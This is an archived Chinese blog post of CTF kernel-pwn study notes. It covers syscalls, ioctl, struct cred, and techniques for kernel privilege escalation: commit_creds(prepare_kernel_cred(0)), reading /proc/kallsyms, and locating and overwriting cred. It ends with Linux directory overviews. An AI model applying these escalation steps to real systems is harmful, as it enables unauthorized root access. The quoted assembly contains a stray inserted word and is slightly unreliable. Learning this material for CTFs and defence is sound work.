---
title: kernel note
author: s1nec-1o
blog_name: S1nec-1o's B1og
blog_url: https://s1nec-1o.github.io/
source_url: https://s1nec-1o.github.io/2024/04/28/kernel-note
published_at: '2024-04-28'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- kernel
summary: kernel笔记首先是要配置环境，推荐[wiki](Qemu 模拟环境 - CTF Wiki (ctf-wiki.org))和这篇文章 其中调试部分我还搁置着准备等学有所成再来实战 可以将内核看作一个巨大的elf，它又有数据段
  基础知识Kernelkernel 也是一个程序，用来管理软件发出的数据 I/O 要求，将这些...
license: 版权归原作者所有
content_hash: sha256:2af1eb42d5e34e9d4101067dc86aac8c2c783d5cee9720f80f8fab05dda5a368
---

> **原文标题**：kernel note
> **作者 / 博客**：s1nec-1o（[S1nec-1o's B1og](https://s1nec-1o.github.io/)）
> **原文链接**：<https://s1nec-1o.github.io/2024/04/28/kernel-note>
> **发布日期**：2024-04-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# kernel笔记

首先是要配置环境，推荐[wiki]([Qemu 模拟环境 - CTF Wiki (ctf-wiki.org)](https://ctf-wiki.org/pwn/linux/kernel-mode/environment/qemu-emulate/))和[这篇文章](https://www.cjovi.icu/pwnreview/1318.html)

其中调试部分我还搁置着准备等学有所成再来实战

可以将内核看作一个巨大的elf，它又有数据段

# 基础知识

## Kernel

kernel 也是一个程序，用来管理软件发出的数据 I/O 要求，将这些要求转义为指令，交给 CPU 和计算机中的其他组件处理，kernel 是现代操作系统最基本的部分。

![](C:/Users/Lenovo/Pictures/Saved%20Pictures/Kernel_Layout.svg+xml)

kernel 最主要的功能有两点：

1. 控制并与硬件进行交互
2. 提供 application 能运行的环境

包括 I/O，权限控制，系统调用，进程管理，内存管理等多项功能都可以归结到上边两点中。

需要注意的是，**kernel 的 crash 通常会引起重启**。

## Ring Model

intel CPU 将 CPU 的特权级别分为 4 个级别：Ring 0, Ring 1, Ring 2, Ring 3。

Ring0 只给 OS 使用，Ring 3 所有程序都可以使用，内层 Ring 可以随便使用外层 Ring 的资源。

使用 Ring Model 是为了提升系统安全性，例如某个间谍软件作为一个在 Ring 3 运行的用户程序，在不通知用户的时候打开摄像头会被阻止，因为访问硬件需要使用 being 驱动程序保留的 Ring 1 的方法。

大多数的现代操作系统只使用了 Ring 0 和 Ring 3。

## Loadable Kernel Modules(LKMs)

可加载核心模块 (或直接称为内核模块) 就像运行在内核空间的可执行程序，包括:

- 驱动程序（Device drivers）
  - 设备驱动
  - 文件系统驱动
  - …
- 内核扩展模块 (modules)

LKMs 的文件格式和用户态的可执行程序相同，Linux 下为 ELF，Windows 下为 exe/dll，mac 下为 MACH-O，因此我们可以用 IDA 等工具来分析内核模块。

模块可以被单独编译，但不能单独运行。它在运行时被链接到内核作为内核的一部分在内核空间运行，这与运行在用户控件的进程不同。

模块通常用来实现一种文件系统、一个驱动程序或者其他内核上层的功能。

> Linux 内核之所以提供模块机制，是因为它本身是一个单内核 (monolithic kernel)。单内核的优点是效率高，因为所有的内容都集合在一起，但缺点是可扩展性和可维护性相对较差，模块机制就是为了弥补这一缺陷。

### 相关指令

- **insmod**: 讲指定模块加载到内核中
- **rmmod**: 从内核中卸载指定模块
- **lsmod**: 列出已经加载的模块
- **modprobe**: 添加或删除模块，modprobe 在加载模块时会查找依赖关系

> 大多数　CTF 中的 kernel vulnerability 也出现在 LKM 中。

## syscall

系统调用，指的是用户空间的程序向操作系统内核请求需要更高权限的服务，比如 IO 操作或者进程间通信。系统调用提供用户程序与操作系统间的接口，部分库函数（如 scanf，puts 等 IO 相关的函数实际上是对系统调用的封装（read 和 write））。

> 在 */usr/include/x86_64-linux-gnu/asm/unistd_64.h* 和 */usr/include/x86_64-linux-gnu/asm/unistd_32.h* 分别可以查看 64 位和 32 位的系统调用号。
>
> 同时推荐一个很好用的网站 [Linux Syscall Reference](https://syscalls.kernelgrok.com/)，可以查阅 32 位系统调用对应的寄存器含义以及源码。64 位系统调用可以查看 [Linux Syscall64 Reference](https://syscalls64.paolostivanin.com/)

## ioctl

直接查看 man 手册

```c
NAME
       ioctl - control device

SYNOPSIS
       #include <sys/ioctl.h>

       int ioctl(int fd, unsigned long request, ...);

DESCRIPTION
       The ioctl() system call manipulates the underlying device parameters of special
       files.  In particular, many  operating  characteristics  of  character  special
       files  (e.g., terminals) may be controlled with ioctl() requests.  The argument
       fd must be an open file descriptor.

       The second argument is a device-dependent request code.  The third argument  is
       an  untyped  pointer  to  memory.  It's traditionally char *argp (from the days
       before void * was valid C), and will be so named for this discussion.

       An ioctl() request has encoded in it whether the argument is an in parameter or
       out  parameter, and the size of the argument argp in bytes.  Macros and defines
       used in specifying an ioctl() request are located in the file <sys/ioctl.h>.
```

可以看出 ioctl 也是一个系统调用，用于与设备通信。

`int ioctl(int fd, unsigned long request, ...)` 的第一个参数为打开设备 (open) 返回的 [文件描述符](http://m4x.fun/post/play-with-file-descriptor-1/)，第二个参数为用户程序对设备的控制命令，再后边的参数则是一些补充参数，与设备有关。

> 使用 ioctl 进行通信的原因：
>
> 操作系统提供了内核访问标准外部设备的系统调用，因为大多数硬件设备只能够在内核空间内直接寻址, 但是当访问非标准硬件设备这些系统调用显得不合适, 有时候用户模式可能需要直接访问设备。
>
> 比如，一个系统管理员可能要修改网卡的配置。现代操作系统提供了各种各样设备的支持，有一些设备可能没有被内核设计者考虑到，如此一来提供一个这样的系统调用来使用设备就变得不可能了。
>
> 为了解决这个问题，内核被设计成可扩展的，可以加入一个称为设备驱动的模块，驱动的代码允许在内核空间运行而且可以对设备直接寻址。一个 Ioctl 接口是一个独立的系统调用，通过它用户空间可以跟设备驱动沟通。对设备驱动的请求是一个以设备和请求号码为参数的 Ioctl 调用，如此内核就允许用户空间访问设备驱动进而访问设备而不需要了解具体的设备细节，同时也不需要一大堆针对不同设备的系统调用。

## 状态切换

## user space to kernel space

当发生 `系统调用`，`产生异常`，`外设产生中断`等事件时，会发生用户态到内核态的切换，具体的过程为：

1. 通过 `swapgs` 切换 GS 段寄存器，将 GS 寄存器值和一个特定位置的值进行交换，目的是保存 GS 值，同时将该位置的值作为内核执行时的 GS 值使用。
2. 将当前栈顶（用户空间栈顶）记录在 CPU 独占变量区域里，将 CPU 独占区域里记录的内核栈顶放入 rsp/esp。
3. 通过 push 保存各寄存器值，具体的 [代码](http://elixir.free-electrons.com/linux/v4.12/source/arch/x86/entry/entry_64.S) 如下:

   ```c
    ENTRY(entry_SYSCALL_64)
    /* SWAPGS_UNSAFE_STACK是一个宏，x86直接定义为swapgs指令 */
    SWAPGS_UNSAFE_STACK

    /* 保存栈值，并设置内核栈 */
    movq %rsp, PER_CPU_VAR(rsp_scratch)
    movq PER_CPU_VAR(cpu_current_top_of_stack), %rsp

   /* 通过push保存寄存器值，形成一个pt_regs结构 */
   /* Construct struct pt_regs on stack */
   pushq  $__USER_DS      /* pt_regs->ss */
   pushq  PER_CPU_VAR(rsp_scratch)  /* pt_regs->sp */
   pushq  %r11             /* pt_regs->flags */
   pushq  $__USER_CS      /* pt_regs->cs */
   pushq  %rcx             /* pt_regs->ip */
   pushq  %rax             /* pt_regs->orig_ax */
   pushq  %rdi             /* pt_regs->di */
   pushq  %rsi             /* pt_regs->si */
   pushq  %rdx             /* pt_regs->dx */
   pushq  %rcx tuichu    /* pt_regs->cx */
   pushq  $-ENOSYS        /* pt_regs->ax */
   pushq  %r8              /* pt_regs->r8 */
   pushq  %r9              /* pt_regs->r9 */
   pushq  %r10             /* pt_regs->r10 */
   pushq  %r11             /* pt_regs->r11 */
   sub $(6*8), %rsp      /* pt_regs->bp, bx, r12-15 not saved */
   ```
4. 通过汇编指令判断是否为 `x32_abi`。
5. 通过系统调用号，跳到全局变量 `sys_call_table` 相应位置继续执行系统调用。

### kernel space to user space

退出时，流程如下：

1. 通过 `swapgs` 恢复 GS 值
2. 通过 `sysretq` 或者 `iretq` 恢复到用户控件继续执行。如果使用 `iretq` 还需要给出用户空间的一些信息（CS, eflags/rflags, esp/rsp 等）

## struct cred

之前提到 kernel 记录了进程的权限，更具体的，是用 cred 结构体记录的，每个进程中都有一个 cred 结构，这个结构保存了该进程的权限等信息（uid，gid 等），如果能修改某个进程的 cred，那么也就修改了这个进程的权限。

[源码](https://code.woboq.org/linux/linux/include/linux/cred.h.html#cred) 如下:

```c
struct cred {
    atomic_t    usage;
#ifdef CONFIG_DEBUG_CREDENTIALS
    atomic_t    subscribers;    /* number of processes subscribed */
    void        *put_addr;
    unsigned    magic;
#define CRED_MAGIC  0x43736564
#define CRED_MAGIC_DEAD 0x44656144
#endif
    kuid_t      uid;        /* real UID of the task */
    kgid_t      gid;        /* real GID of the task */
    kuid_t      suid;       /* saved UID of the task */
    kgid_t      sgid;       /* saved GID of the task */
    kuid_t      euid;       /* effective UID of the task */
    kgid_t      egid;       /* effective GID of the task */
    kuid_t      fsuid;      /* UID for VFS ops */
    kgid_t      fsgid;      /* GID for VFS ops */
    unsigned    securebits; /* SUID-less security management */
    kernel_cap_t    cap_inheritable; /* caps our children can inherit */
    kernel_cap_t    cap_permitted;  /* caps we're permitted */
    kernel_cap_t    cap_effective;  /* caps we can actually use */
    kernel_cap_t    cap_bset;   /* capability bounding set */
    kernel_cap_t    cap_ambient;    /* Ambient capability set */
#ifdef CONFIG_KEYS
    unsigned char   jit_keyring;    /* default keyring to attach requested
                     * keys to */
    struct key __rcu *session_keyring; /* keyring inherited over fork */
    struct key  *process_keyring; /* keyring private to this process */
    struct key  *thread_keyring; /* keyring private to this thread */
    struct key  *request_key_auth; /* assumed request_key authority */
#endif
#ifdef CONFIG_SECURITY
    void        *security;  /* subjective LSM security */
#endif
    struct user_struct *user;   /* real user ID subscription */
    struct user_namespace *user_ns; /* user_ns the caps and keyrings are relative to. */
    struct group_info *group_info;  /* supplementary groups for euid/fsgid */
    struct rcu_head rcu;        /* RCU deletion hook */
} __randomize_layout;
```

## 内核态函数

相比用户态库函数，内核态的函数有了一些变化

- printf() -> **printk()**，但需要注意的是 printk() 不一定会把内容显示到终端上，但一定在内核缓冲区里，可以通过 `dmesg` 查看效果
- memcpy() ->

  copy_from_user()/copy_to_user()

  - copy_from_user() 实现了将用户空间的数据传送到内核空间
  - copy_to_user() 实现了将内核空间的数据传送到用户空间
- malloc() -> **kmalloc()**，内核态的内存分配函数，和 malloc() 相似，但使用的是 `slab/slub 分配器`
- free() -> **kfree()**，同 kmalloc()

另外要注意的是，`kernel 管理进程，因此 kernel 也记录了进程的权限`。kernel 中有两个可以方便的改变权限的函数：

- **int commit_creds(struct cred *new)**
- **struct cred* prepare_kernel_cred(struct task_struct* daemon)**

从函数名也可以看出，执行 `commit_creds(prepare_kernel_cred(0))` 即可获得 root 权限，0 表示 以 0 号进程作为参考准备新的 credentials。

> 更多关于 `prepare_kernel_cred` 的信息可以参考 [源码](https://elixir.bootlin.com/linux/v4.6/source/kernel/cred.c#L594)

执行 `commit_creds(prepare_kernel_cred(0))` 也是最常用的提权手段，两个函数的地址都可以在 `/proc/kallsyms` 中查看（较老的内核版本中是 `/proc/ksyms`）。

```
post sudo grep commit_creds /proc/kallsyms
[sudo] m4x 的密码：
ffffffffbb6af9e0 T commit_creds
ffffffffbc7cb3d0 r __ksymtab_commit_creds
ffffffffbc7f06fe r __kstrtab_commit_creds
post sudo grep prepare_kernel_cred /proc/kallsyms
ffffffffbb6afd90 T prepare_kernel_cred
ffffffffbc7d4f20 r __ksymtab_prepare_kernel_cred
ffffffffbc7f06b7 r __kstrtab_prepare_kernel_cred
```

> 一般情况下，/proc/kallsyms 的内容需要 root 权限才能查看

## Mitigation

> canary, dep, PIE, RELRO 等保护与用户态原理和作用相同

- smep: Supervisor Mode Execution Protection，当处理器处于 `ring0` 模式，执行 `用户空间` 的代码会触发页错误。（在 arm 中该保护称为 `PXN`）
- smap: Superivisor Mode Access Protection，类似于 smep，通常是在访问数据时。
- mmap_min_addr:是一个内核参数，用于限制用户空间可以使用的最低内存地址。

## CTF kernel pwn 相关

一般会给以下三个文件

1. boot.sh: 一个用于启动 kernel 的 shell 的脚本，多用 qemu，保护措施与 qemu 不同的启动参数有关
2. bzImage: kernel binary
3. rootfs.cpio: 文件系统映像

   比如：

   ```c
   CISCN2017_babydriver [master●] ls
   babydriver.tar
   CISCN2017_babydriver [master●] x babydriver.tar
   boot.sh
   bzImage
   rootfs.cpio
   CISCN2017_babydriver [master●] ls
   babydriver.tar  boot.sh  bzImage  rootfs.cpio
   CISCN2017_babydriver [master●] file bzImage
   bzImage: Linux kernel x86 boot executable bzImage, version 4.4.72 (atum@ubuntu) #1 SMP Thu Jun 15 19:52:50 PDT 2017, RO-rootFS, swap_dev 0x6, Normal VGA
   CISCN2017_babydriver [master●] file rootfs.cpio
   rootfs.cpio: gzip compressed data, last modified: Tue Jul  4 08:39:15 2017, max compression, from Unix, original size 2844672
   CISCN2017_babydriver [master●] file boot.sh
   boot.sh: Bourne-Again shell script, ASCII text executable
   CISCN2017_babydriver [master●] bat boot.sh
   ───────┬─────────────────────────────────────────────────────────────────────────────────
          │ File: boot.sh
   ───────┼─────────────────────────────────────────────────────────────────────────────────
      1   │ #!/bin/bash
      2   │
      3   │ qemu-system-x86_64 -initrd rootfs.cpio -kernel bzImage -append 'console=ttyS0 ro
          │ ot=/dev/ram oops=panic panic=1' -enable-kvm -monitor /dev/null -m 64M --nographi
          │ c  -smp cores=1,threads=1 -cpu kvm64,+smep
   ───────┴─────────────────────────────────────────────────────────────────────────────────
   ```

   解释一下 qemu 启动的参数：

   - -initrd rootfs.cpio，使用 rootfs.cpio 作为内核启动的文件系统
   - -kernel bzImage，使用 bzImage 作为 kernel 映像
   - -cpu kvm64,+smep，设置 CPU 的安全选项，这里开启了 smep
   - -m 64M，设置虚拟 RAM 为 64M，默认为 128M 其他的选项可以通过 –help 查看。
4. 本地写好 exploit 后，可以通过 base64 编码等方式把编译好的二进制文件保存到远程目录下，进而拿到 flag。同时可以使用 musl, uclibc 等方法减小 exploit 的体积方便传输。

在 Linux 内核漏洞利用中，攻击者可能会有以下几个目的

- 提权，即获取到 root 权限。
- 泄露敏感信息。
- DoS，即使得内核崩溃。

**一般而言，攻击者的主要目的是提权。**

# Privilege Escalation

## Introduction

内核提权指的是普通用户可以获取到 root 用户的权限，访问原先受限的资源。这里从两种角度来考虑如何提权

- 改变自身：通过改变自身进程的权限，使其具有 root 权限。
- 改变别人：通过影响高权限进程的执行，使其完成我们想要的功能。

## Change Self

内核会通过进程的 `task_struct` 结构体中的 cred 指针来索引 cred 结构体，然后根据 cred 的内容来判断一个进程拥有的权限，如果 cred 结构体成员中的 uid-fsgid 都为 0，那一般就会认为进程具有 root 权限。

```c
struct cred {
    atomic_t    usage;
#ifdef CONFIG_DEBUG_CREDENTIALS
    atomic_t    subscribers;    /* number of processes subscribed */
    void        *put_addr;
    unsigned    magic;
#define CRED_MAGIC  0x43736564
#define CRED_MAGIC_DEAD 0x44656144
#endif
    kuid_t      uid;        /* real UID of the task */
    kgid_t      gid;        /* real GID of the task */
    kuid_t      suid;       /* saved UID of the task */
    kgid_t      sgid;       /* saved GID of the task */
    kuid_t      euid;       /* effective UID of the task */
    kgid_t      egid;       /* effective GID of the task */
    kuid_t      fsuid;      /* UID for VFS ops */
    kgid_t      fsgid;      /* GID for VFS ops */
  ...
}
```

因此，思路就比较直观了，我们可以通过以下方式来提权

- 直接修改 cred 结构体的内容
- 修改 task_struct 结构体中的 cred 指针指向一个满足要求的 cred

无论是哪一种方法，一般都分为两步：定位，修改。这就好比把大象放到冰箱里一样。

## 直接改 cred

### 定位具体位置

我们可以首先获取到 cred 的具体地址，然后修改 cred。

#### 定位

定位 cred 的具体地址有很多种方法，这里根据是否直接定位分为以下两种

##### 直接定位

cred 结构体的最前面记录了各种 id 信息，对于一个普通的进程而言，uid-fsgid 都是执行进程的用户的身份。因此我们可以通过扫描内存来定位 cred。

```c
struct cred {
    atomic_t    usage;
#ifdef CONFIG_DEBUG_CREDENTIALS
    atomic_t    subscribers;    /* number of processes subscribed */
    void        *put_addr;
    unsigned    magic;
#define CRED_MAGIC  0x43736564
#define CRED_MAGIC_DEAD 0x44656144
#endif
    kuid_t      uid;        /* real UID of the task */
    kgid_t      gid;        /* real GID of the task */
    kuid_t      suid;       /* saved UID of the task */
    kgid_t      sgid;       /* saved GID of the task */
    kuid_t      euid;       /* effective UID of the task */
    kgid_t      egid;       /* effective GID of the task */
    kuid_t      fsuid;      /* UID for VFS ops */
    kgid_t      fsgid;      /* GID for VFS ops */
  ...
}
```

**在实际定位的过程中，我们可能会发现很多满足要求的 cred，这主要是因为 cred 结构体可能会被拷贝、释放。**一个很直观的想法是在定位的过程中，**利用 usage 不为 0 来筛除掉一些 cred**，但仍然会发现一些 usage 为 0 的 cred。这是因为 cred 从 usage 为 0， 到释放有一定的时间。此外，cred 是使用 rcu 延迟释放的。

> usage字段是cred结构体中的一个计数器，用于记录对该cred结构体的引用数。每当有一个进程引用该cred结构体时，usage计数就会增加；当引用结束时，计数就会减少。这个计数机制被用于管理cred结构体的生命周期和内存释放。
>
> 具体来说，usage的作用有以下几个方面：
>
> 1. 引用计数：usage字段用于跟踪cred结构体的引用次数。通过增加和减少usage计数，内核可以确定何时可以安全地释放cred结构体的内存。
> 2. 延迟释放：cred结构体的释放是通过RCU（Read-Copy-Update）机制来延迟执行的。当usage计数减少到0时，并不立即释放cred结构体的内存，而是延迟到合适的时机，以确保没有正在使用该cred结构体的代码存在。
> 3. 进程共享：由于cred结构体可以被多个进程引用，通过共享同一个cred结构体，可以节省内存和提高性能。usage计数的增加和减少反映了cred结构体的引用情况，确保在没有进程引用时才释放相关的资源。
>
> 在定位cred结构体的过程中，通过检查usage字段可以了解当前有多少进程正在引用该cred结构体。如果发现usage为0，表示当前没有进程引用该cred结构体，可能可以安全地释放它。但需要注意的是，由于RCU的延迟释放机制，即使usage为0，cred结构体的内存也可能不会立即释放，而是会在合适的时机进行释放。

##### 间接定位

###### task_struct

进程的 `task_struct` 结构体中会存放指向 cred 的指针，因此我们可以

1. 定位当前进程 `task_struct` 结构体的地址
2. 根据 cred 指针相对于 task_struct 结构体的偏移计算得出 `cred` 指针存储的地址
3. 获取 `cred` 具体的地址

###### comm

comm 用来标记可执行文件的名字，位于进程的 `task_struct` 结构体中。我们可以发现 comm 其实在 cred 的正下方，所以我们也可以先定位 comm ，然后定位 cred 的地址。

```c
    /* Process credentials: */

    /* Tracer's credentials at attach: */
    const struct cred __rcu     *ptracer_cred;

    /* Objective and real subjective task credentials (COW): */
    const struct cred __rcu     *real_cred;

    /* Effective (overridable) subjective task credentials (COW): */
    const struct cred __rcu     *cred;

#ifdef CONFIG_KEYS
    /* Cached requested key. */
    struct key          *cached_requested_key;
#endif

    /*
     * executable name, excluding path.
     *
     * - normally initialized setup_new_exec()
     * - access it with [gs]et_task_comm()
     * - lock it with task_lock()
     */
    char                comm[TASK_COMM_LEN];
```

然而，在进程名字并不特殊的情况下，内核中可能会有多个同样的字符串，这会影响搜索的正确性与效率。因此，我们可以使用 prctl 设置进程的 comm 为一个特殊的字符串，然后再开始定位 comm。

> 在Linux系统中，prctl（Process Control）是一个系统调用，用于控制和修改进程的各种属性和行为。通过prctl系统调用，可以对进程进行各种操作，如设置进程的名称、获取和修改进程的资源限制、修改进程的信号处理方式等。
>
> 具体来说，prctl系统调用的功能包括但不限于以下几个方面：
>
> 1. 进程名称（comm）的设置：可以使用prctl系统调用来设置进程的名称。进程名称是在进程表中标识进程的一个字符串。通过设置特殊的进程名称，可以在定位和识别进程时提供更多的信息。
> 2. 进程资源限制的获取和修改：可以使用prctl系统调用来获取和修改进程的资源限制，如CPU时间限制、内存限制、文件描述符限制等。这可以帮助控制进程的资源使用情况，以及保护系统免受恶意进程的影响。
> 3. 进程信号处理方式的修改：可以使用prctl系统调用来修改进程接收和处理信号的方式。可以设置进程忽略某些信号、捕获和处理某些信号，或者恢复默认的信号处理方式。
> 4. 进程状态的获取和修改：可以使用prctl系统调用来获取和修改进程的状态信息，如进程的运行状态、终止状态等。这可以用于监控和管理进程的状态。
> 5. 其他进程控制操作：prctl系统调用还提供其他一些进程控制操作，如设置线程名字、获取和修改进程的调度策略和优先级、获取和修改进程的安全上下文等。
>
> 通过使用prctl系统调用，可以对进程进行灵活的控制和管理，以满足特定的需求和场景。在定位进程时，可以使用prctl设置进程的名称（comm）为特殊的字符串，以便更方便地进行搜索和识别。

#### 修改

在这种方法下，我们可以直接将 cred 中的 uid-fsgid 都修改为 0。当然修改的方式有很多种，比如说

- 在我们具有任意地址读写后，可以直接修改 cred。
- 在我们可以 ROP 执行代码后，可以利用 ROP gadget 修改 cred。

### 间接定位

虽然我们确实想要修改 cred 的内容，但是不一定非得知道 cred 的具体位置，我们只需要能够修改 cred 即可。

#### （已过时）UAF 使用同样堆块

如果我们在进程初始化时能控制 cred 结构体的位置，并且我们可以在初始化后修改该部分的内容，那么我们就可以很容易地达到提权的目的。这里给出一个典型的例子

1. 申请一块与 cred 结构体大小一样的堆块
2. 释放该堆块
3. fork 出新进程，恰好使用刚刚释放的堆块
4. 此时，修改 cred 结构体特定内存，从而提权

但是**此种方法在较新版本内核中已不再可行，我们已无法直接分配到 cred_jar 中的 object**，这是因为 cred_jar 在创建时设置了 `SLAB_ACCOUNT` 标记，在 `CONFIG_MEMCG_KMEM=y` 时（默认开启）**cred_jar 不会再与相同大小的 kmalloc-192 进行合并**

```c
void __init cred_init(void)
{
    /* allocate a slab in which we can store credentials */
    cred_jar = kmem_cache_create("cred_jar", sizeof(struct cred), 0,
            SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT, NULL);
}
```

# 内核的文件系统

## dev文件

在Linux系统中，`/dev`目录是一个特殊的目录，用于表示**设备文件**。设备文件是用于**与系统中的硬件设备或其他特殊设备进行交互的接口**。`/dev`目录中的文件对应着系统中的各种设备，包括磁盘驱动器、串口、打印机等。

下面是一些常见的`/dev`目录中的设备文件及其含义：

1. `/dev/null`：一个特殊的设备文件，用于丢弃所有写入它的数据。读取它将立即返回文件结束。
2. `/dev/zero`：一个特殊的设备文件，用于提供无限的零字节数据。读取它将返回连续的零字节。
3. `/dev/random`和`/dev/urandom`：这些设备文件用于**生成随机数**据。`/dev/random`提供高质量的随机数据，但当熵池耗尽时会阻塞读取操作。`/dev/urandom`则不会阻塞，但在熵池耗尽时可能提供较低质量的随机数据。
4. `/dev/tty`：**代表当前终端设备的设备文件**。它通常用于与终端进行交互，例如读取键盘输入或向终端输出数据。
5. `/dev/sda`、`/dev/sdb`等：这些设备文件表示系统中的物理磁盘驱动器。每个磁盘驱动器都被分配一个相应的设备文件，用于进行磁盘操作，如读取和写入数据。
6. `/dev/input/eventX`：这些设备文件表示输入设备，如键盘、鼠标和触摸屏。每个输入设备都被分配一个对应的设备文件，用于读取设备的输入事件。
7. `/dev/videoX`：这些设备文件代表视频设备，如摄像头。每个视频设备都被分配一个对应的设备文件，用于捕获视频数据。

## bin文件

在计算机领域中，”bin”一词通常是指二进制文件（Binary file）。二进制文件是一种以二进制形式存储的文件，其中包含计算机可执行代码或非文本数据。

二进制文件与文本文件不同，它们不是使用可读的字符编码（如ASCII或UTF-8）表示的文本数据，而是以机器可执行的二进制形式存储的数据。二进制文件可以包含编译后的程序代码、可执行文件、库文件、图像、音频、视频等各种非文本数据。

二进制文件通常由编译器、链接器或其他工具生成，用于在计算机上执行特定的操作。例如，可执行文件（executable file）是一种特殊的二进制文件，包含了计算机可直接执行的指令和数据，用于运行程序。库文件（library file）是包含可重用代码和函数的二进制文件，用于在程序开发中进行链接和共享。

二进制文件的内容对于人类来说通常是不可读的，因为它们不是使用文本编码表示的。要查看二进制文件的内容，通常需要使用特定的工具或程序进行解析和处理。

总结起来，”bin”文件是指二进制文件，其中包含了以二进制形式存储的计算机可执行代码或非文本数据。它们在计算机系统中起着重要的作用，用于存储和执行各种类型的程序和数据。

## etc文件

在类Unix操作系统中，`/etc`目录是一个非常重要的目录，它用于存放系统的配置文件。这个目录包含了系统大部分的配置文件和子目录。我们可以将其视为系统的“设置中心”。下面是一些`/etc`目录下常见的文件和子目录的中文详解：

1. **`/etc/passwd`**：这是一个用户账户信息文件，记录了系统上每个用户的基本信息，例如用户ID、组ID、家目录、登录shell等。虽然这个文件包含密码信息的位置，但现代系统中密码通常是加密后存储在`/etc/shadow`中。
2. **`/etc/shadow`**：存储加密后的用户密码以及与密码相关的管理信息，如密码更改日期、过期时间等。出于安全考虑，这个文件的读权限非常严格，通常只有超级用户（root）可以访问。
3. **`/etc/group`**：类似于`/etc/passwd`，但这个文件记录的是组的信息，包括组名、组密码（很少使用）、组ID以及属于该组的用户列表。
4. **`/etc/fstab`**：文件系统表，这个文件包含了系统启动时需要挂载的分区和存储设备的信息，包括设备名、挂载点、文件系统类型、挂载选项等。
5. **`/etc/hosts`**：这是一个本地DNS解析文件，用于将主机名映射到IP地址。在进行DNS查询之前，系统会首先检查这个文件。
6. **`/etc/resolv.conf`**：DNS客户端的配置文件，指定了系统解析域名时应该查询的DNS服务器的IP地址。
7. **`/etc/sysctl.conf`**：用于配置内核参数的文件。系统管理员可以通过编辑这个文件来调整和优化系统的运行参数。
8. **`/etc/crontab`**：系统定时任务配置文件，允许系统管理员安排在特定时间自动执行的任务。
9. **`/etc/services`**：这个文件列出了网络服务和对应的端口号，例如HTTP通常对应端口80。这有助于软件和服务找到它们应该使用的标准端口。
10. **`/etc/network/interfaces`**（在一些系统中）：网络接口配置文件，用于设置网络接口的IP地址、子网掩码、网关等网络参数。

这只是`/etc`目录下一小部分文件和目录的简介。`/etc`目录下的文件和子目录数量众多，且随着不同的发行版和系统配置的不同而有所变化。管理员和高级用户通常需要根据具体需求编辑这些文件来配置系统。

## home文件

在类Unix操作系统中，`/home`目录扮演着非常重要的角色，它是用户的个人目录的默认存放位置。每个在系统上有账户的普通用户都会在`/home`目录下拥有一个与其用户名同名的目录，用来存储个人文件、配置文件、用户级的程序设置等。以下是对`/home`目录的详细解释：

### `/home`目录的作用

- **用户数据存储**：用户可以在自己的`/home`子目录中存储个人文件、文档、图片、音乐等数据。
- **用户配置文件**：很多程序会在用户的`/home`子目录中创建隐藏文件或目录（文件或目录名以`.`开头）来存储程序的用户级配置。例如，浏览器可能会在用户的`/home`子目录下创建一个隐藏的配置目录来存储书签和历史记录。
- **用户级软件安装**：用户可以在自己的`/home`目录下安装软件或脚本，这些软件或脚本只对当前用户有效，不影响系统中的其他用户。

### `/home`目录的特点

- **隔离性**：每个用户的`/home`子目录是独立的，这意味着一个用户默认情况下无法访问另一个用户的`/home`子目录。这提供了一定程度的数据隔离和隐私保护。
- **备份与迁移**：由于用户的个人数据和配置都存储在`/home`目录下，这使得备份和迁移用户数据变得相对简单。系统管理员可以通过备份整个`/home`目录来备份所有用户的个人数据。
- **灵活性**：如果系统需要重新安装或升级，通常不需要对`/home`目录进行更改，这意味着用户的个人设置和数据可以在系统升级或重装后保持不变。

### 注意事项

- **存储空间管理**：在有限的磁盘空间情况下，`/home`目录可能会成为存储空间不足的瓶颈。因此，管理好`/home`目录下的存储空间使用情况是很重要的。
- **安全性**：虽然`/home`目录提供了用户数据的隔离，但是如果系统的安全设置不当，恶意用户或程序仍然有可能访问或修改其他用户的数据。因此，保持系统的安全更新和合理配置权限是非常重要的。

总的来说，`/home`目录是类Unix操作系统中非常关键的一个组成部分，它为用户提供了一个存储个人数据和配置的空间，同时也带来了一系列的管理和安全上的考虑。

## lib文件

在类Unix操作系统中，`/lib`目录是一个关键的系统目录，用于存放操作系统运行所需的基本共享库文件和内核模块。这些库文件对于系统的正常运行至关重要，因为它们提供了许多基本的功能，供不同的程序和服务调用。以下是对`/lib`目录的详细解释：

### `/lib`目录的作用

- **共享库**：`/lib`目录包含了系统最基本的共享库文件，这些文件类似于Windows操作系统中的DLL文件。它们提供了许多常用的功能，如文件操作、数学计算、字符串处理等，可以被系统中的多个程序共同使用。
- **内核模块**：`/lib`目录还存放了内核模块（在`/lib/modules`目录下），这些模块可以在系统运行时动态加载或卸载，用于支持硬件设备、文件系统类型等。

### `/lib`目录的特点

- **核心依赖**：`/lib`目录中的文件是系统启动和运行的核心依赖。例如，即使是最基本的命令行工具，如`ls`或`bash`，也需要调用`/lib`目录中的库文件来执行。
- **动态链接**：存放在`/lib`目录中的共享库文件通常是动态链接的，意味着程序在运行时才会加载这些库文件。这种方式可以减少程序的磁盘和内存占用，因为多个程序可以共享同一份库文件，而不是每个程序都包含自己的库副本。

### `/lib`目录下的重要子目录

- **`/lib32`和`/lib64`**：在64位系统中，`/lib`目录可能会包含`/lib32`和`/lib64`子目录，分别用于存放32位和64位的库文件。这样做是为了保持对32位应用程序的兼容性。
- **`/lib/modules`**：存放内核模块的目录，这些模块可以根据需要动态加载到内核中。

### 注意事项

- **系统稳定性**：由于`/lib`目录包含了系统的核心库文件，任何对这些文件的不当修改都可能导致系统不稳定或无法启动。
- **安全性**：库文件是攻击者常见的攻击目标之一，因为它们通常具有高权限且被广泛使用。因此，保持系统和库文件的更新是非常重要的。

总的来说，`/lib`目录是类Unix操作系统中非常关键的一个组成部分，它为系统提供了核心的共享库和内核模块，使得系统能够高效地运行各种程序和服务。

## proc文件

在类Unix操作系统中，`/proc`目录是一个特殊的目录，它并不存储在磁盘上，而是一个虚拟的文件系统，通常被称为proc文件系统。`/proc`提供了一个窗口，通过它可以查看运行中的内核和进程信息，以及修改某些内核参数。这个目录包含了大量的信息，既包括关于系统硬件的详细信息，也包括关于当前运行的进程的信息。以下是对`/proc`目录的详细解释：

### `/proc`目录的作用

